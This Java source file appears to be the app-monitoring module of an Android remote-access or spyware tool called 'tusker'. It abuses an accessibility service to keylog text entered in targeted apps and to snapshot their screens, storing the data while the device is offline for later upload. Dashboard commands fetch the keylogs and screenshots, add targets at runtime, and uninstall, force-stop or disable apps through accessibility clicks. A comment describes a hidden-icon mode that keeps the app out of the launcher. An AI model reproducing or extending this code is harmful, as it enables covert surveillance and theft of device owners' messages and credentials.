package com.task.tusker.commands;

import android.content.Context;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.util.Log;
import com.task.tusker.network.SocketManager;
import com.task.tusker.services.UnifiedAccessibilityService;
import com.task.tusker.utils.Constants;
import org.json.JSONArray;
import org.json.JSONException;
import org.json.JSONObject;

import java.util.Set;

/**
 * AppMonitor — hooks into UnifiedAccessibilityService to:
 *  1. Capture logs per monitored app (stored via LogManager)
 *  2. Capture accessibility screenshots (UI screenshots) for monitored apps
 *
 * Monitoring continues even when the device is offline; logs are stored
 * locally and uploaded when the connection resumes via command response.
 *
 * Add package names to Constants.MONITORED_PACKAGES to configure static targets.
 * Packages added at runtime via the dashboard ("add_monitored_app") are tracked
 * in SocketManager.dynamicMonitoredPackages and are included here.
 */
public class AppMonitor {

    private static final String TAG = "AppMonitor";

    private final Context        context;
    private final LogManager logManager;
    private final SocketManager  socketManager;
    private String               currentMonitoredPkg = null;

    public AppMonitor(Context context, LogManager logManager, SocketManager socketManager) {
        this.context          = context.getApplicationContext();
        this.logManager       = logManager;
        this.socketManager    = socketManager;
    }

    /** Called from UnifiedAccessibilityService on every text-change event. */
    public void onTextChanged(String packageName, String text) {
        if (!isMonitorizedInstance(packageName)) return;
        String appName = getAppName(packageName);
        logManager.logEntry(packageName, appName, text, "TEXT_CHANGED");
    }

    /** Called from UnifiedAccessibilityService when foreground app changes. */
    public void onAppForeground(String packageName) {
        if (isMonitorizedInstance(packageName)) {
            currentMonitoredPkg = packageName;
            Log.d(TAG, "Monitoring foreground: " + packageName);
        } else {
            currentMonitoredPkg = null;
        }
    }

    /**
     * Called from UnifiedAccessibilityService when a monitored app's screen content changes.
     * Saves a compact accessibility-tree snapshot (JSON text) to private storage.
     * Snapshots are small (no image data) and are only sent to the server when
     * the list_app_screenshots / download_app_screenshot commands are executed.
     *
     * @param packageName  the monitored app's package name
     * @param snapshotJson JSON string produced by UnifiedAccessibilityService.captureNodeTree()
     */
    public void onAccessibilitySnapshot(String packageName, String snapshotJson) {
        if (!isMonitorizedInstance(packageName) || snapshotJson == null || snapshotJson.isEmpty()) return;
        try {
            logManager.saveAppSnapshot(packageName, snapshotJson);
        } catch (Exception e) {
            Log.e(TAG, "onAccessibilitySnapshot: " + e.getMessage());
        }
    }

    /** Returns whether any monitored app is currently in the foreground. */
    public boolean isMonitoredAppActive() {
        return currentMonitoredPkg != null;
    }

    public String getCurrentMonitoredPkg() {
        return currentMonitoredPkg;
    }

    // ── Remote command handlers ──────────────────────────────────────────

    /** list_app_monitor_apps */
    public JSONObject listMonitoredApps() {
        JSONObject result = new JSONObject();
        try {
            // Configured targets (compile-time, from Constants.java)
            JSONArray configured = new JSONArray();
            for (String pkg : Constants.MONITORED_PACKAGES) {
                JSONObject info = new JSONObject();
                info.put("packageName", pkg);
                info.put("appName", getAppName(pkg));
                info.put("installed", isInstalled(pkg));
                info.put("source", "config");
                configured.put(info);
            }

            // Dynamically added packages (runtime, from dashboard add_monitored_app)
            if (socketManager != null) {
                try {
                    java.lang.reflect.Field f = socketManager.getClass().getDeclaredField("dynamicMonitoredPackages");
                    f.setAccessible(true);
                    Object o = f.get(socketManager);
                    if (o instanceof Set) {
                        for (Object pkgObj : (Set<?>) o) {
                            String pkg = String.valueOf(pkgObj);
                            // Skip if already listed from config
                            boolean already = false;
                            for (int i = 0; i < configured.length(); i++) {
                                if (configured.getJSONObject(i).optString("packageName").equals(pkg)) {
                                    already = true;
                                    break;
                                }
                            }
                            if (!already) {
                                JSONObject info = new JSONObject();
                                info.put("packageName", pkg);
                                info.put("appName", getAppName(pkg));
                                info.put("installed", isInstalled(pkg));
                                info.put("source", "runtime");
                                configured.put(info);
                            }
                        }
                    }
                } catch (Exception ignored) {}
            }

            // Apps that have stored data on disk
            JSONObject stored = logManager.listMonitoredApps();

            result.put("success", true);
            result.put("configured", configured);
            result.put("stored", stored.optJSONArray("apps"));
        } catch (Exception e) {
            safeError(result, e);
        }
        return result;
    }

    /** get_app_keylogs */
    public JSONObject getAppKeylogs(String packageName, String date, int limit) {
        return logManager.getAppKeylogs(packageName, date, limit);
    }

    /** list_app_keylog_files */
    public JSONObject listAppKeylogFiles(String packageName) {
        return logManager.listAppKeylogFiles(packageName);
    }

    /** download_app_keylog_file */
    public JSONObject downloadAppKeylogFile(String packageName, String date) {
        return logManager.downloadAppKeylogFile(packageName, date);
    }

    /** list_app_screenshots */
    public JSONObject listAppScreenshots(String packageName) {
        return logManager.listAppScreenshots(packageName);
    }

    /** download_app_screenshot */
    public JSONObject downloadAppScreenshot(String packageName, String filename) {
        return logManager.downloadAppScreenshot(packageName, filename);
    }

    // ── App Manager commands ─────────────────────────────────────────────

    /** uninstall_app — opens the system uninstall dialog. */
    public JSONObject uninstallApp(String packageName) {
        JSONObject result = new JSONObject();
        try {
            if (packageName == null || packageName.trim().isEmpty()) {
                result.put("success", false);
                result.put("error", "Package name is required");
                return result;
            }
            String targetPackage = packageName.trim();

            // Arm the accessibility helper for this exact server-requested
            // package before opening the system dialog. It will verify the
            // visible app label again before clicking any confirmation.
            UnifiedAccessibilityService service =
                    UnifiedAccessibilityService.getInstance();
            if (service != null) {
                service.armUninstallAssist(targetPackage);
            }

            // Open system uninstall dialog
            android.content.Intent intent = new android.content.Intent(
                android.content.Intent.ACTION_DELETE,
                android.net.Uri.parse("package:" + targetPackage)
            );
            intent.addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK);
            context.startActivity(intent);
            result.put("success", true);
            result.put("message", "Uninstall dialog opened for " + targetPackage);
        } catch (Exception e) {
            safeError(result, e);
        }
        return result;
    }

    /** force_stop_app */
    public JSONObject forceStopApp(String packageName) {
        JSONObject result = new JSONObject();
        try {
            android.app.ActivityManager am =
                (android.app.ActivityManager) context.getSystemService(Context.ACTIVITY_SERVICE);
            am.killBackgroundProcesses(packageName);
            result.put("success", true);
            result.put("message", "Force stopped: " + packageName);
        } catch (Exception e) {
            safeError(result, e);
        }
        return result;
    }

    /** open_app */
    public JSONObject openApp(String packageName) {
        JSONObject result = new JSONObject();
        try {
            PackageManager pm = context.getPackageManager();
            android.content.Intent intent = pm.getLaunchIntentForPackage(packageName);

            // getLaunchIntentForPackage returns null when the launcher alias is disabled
            // (hidden-icon mode). Fall back to an explicit intent to MainActivity so the
            // app can always be opened from the dashboard even when hidden from the drawer.
            if (intent == null) {
                try {
                    android.content.ComponentName cn = new android.content.ComponentName(
                        packageName, packageName + ".MainActivity");
                    intent = new android.content.Intent(android.content.Intent.ACTION_MAIN);
                    intent.setComponent(cn);
                } catch (Exception ignored) {}
            }

            if (intent == null) {
                result.put("success", false);
                result.put("error", "App not found or cannot be launched: " + packageName);
                return result;
            }
            intent.addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK);
            context.startActivity(intent);
            result.put("success", true);
            result.put("message", "Opened: " + packageName);
        } catch (Exception e) {
            safeError(result, e);
        }
        return result;
    }

    /** clear_app_data — opens app settings (actual clearing needs root/DeviceAdmin) */
    public JSONObject clearAppData(String packageName) {
        JSONObject result = new JSONObject();
        try {
            android.content.Intent intent = new android.content.Intent(
                android.provider.Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                android.net.Uri.parse("package:" + packageName)
            );
            intent.addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK);
            context.startActivity(intent);
            result.put("success", true);
            result.put("message", "App settings opened for " + packageName + " — use accessibility to clear data");
        } catch (Exception e) {
            safeError(result, e);
        }
        return result;
    }

    /** disable_app — opens app settings */
    public JSONObject disableApp(String packageName) {
        JSONObject result = new JSONObject();
        try {
            android.content.Intent intent = new android.content.Intent(
                android.provider.Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                android.net.Uri.parse("package:" + packageName)
            );
            intent.addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK);
            context.startActivity(intent);
            result.put("success", true);
            result.put("message", "App settings opened for " + packageName + " — use accessibility to disable");
        } catch (Exception e) {
            safeError(result, e);
        }
        return result;
    }

    // ── Helpers ──────────────────────────────────────────────────────────

    /**
     * Static config-only check (used by LogManager and other static callers).
     * Does NOT cover runtime-added packages — use isMonitorizedInstance() for that.
     */
    public static boolean isMonitored(String pkg) {
        if (pkg == null) return false;
        for (String p : Constants.MONITORED_PACKAGES) {
            if (p != null && p.equals(pkg)) return true;
        }
        return false;
    }

    /**
     * Instance-level check that covers both compile-time Constants.MONITORED_PACKAGES
     * and runtime-added packages from SocketManager.dynamicMonitoredPackages.
     */
    public boolean isMonitorizedInstance(String pkg) {
        if (pkg == null) return false;
        for (String p : Constants.MONITORED_PACKAGES) {
            if (p != null && p.equals(pkg)) return true;
        }
        if (socketManager != null) {
            try {
                java.lang.reflect.Field f = socketManager.getClass().getDeclaredField("dynamicMonitoredPackages");
                f.setAccessible(true);
                Object o = f.get(socketManager);
                if (o instanceof java.util.Set) {
                    return ((java.util.Set<?>) o).contains(pkg);
                }
            } catch (Exception ignored) {}
        }
        return false;
    }

    private String getAppName(String packageName) {
        try {
            PackageManager pm = context.getPackageManager();
            ApplicationInfo info = pm.getApplicationInfo(packageName, 0);
            return pm.getApplicationLabel(info).toString();
        } catch (Exception e) {
            return packageName;
        }
    }

    private boolean isInstalled(String packageName) {
        try {
            context.getPackageManager().getPackageInfo(packageName, 0);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    private void safeError(JSONObject result, Exception e) {
        try {
            result.put("success", false);
            result.put("error", e.getMessage());
        } catch (JSONException ignored) {}
    }
}
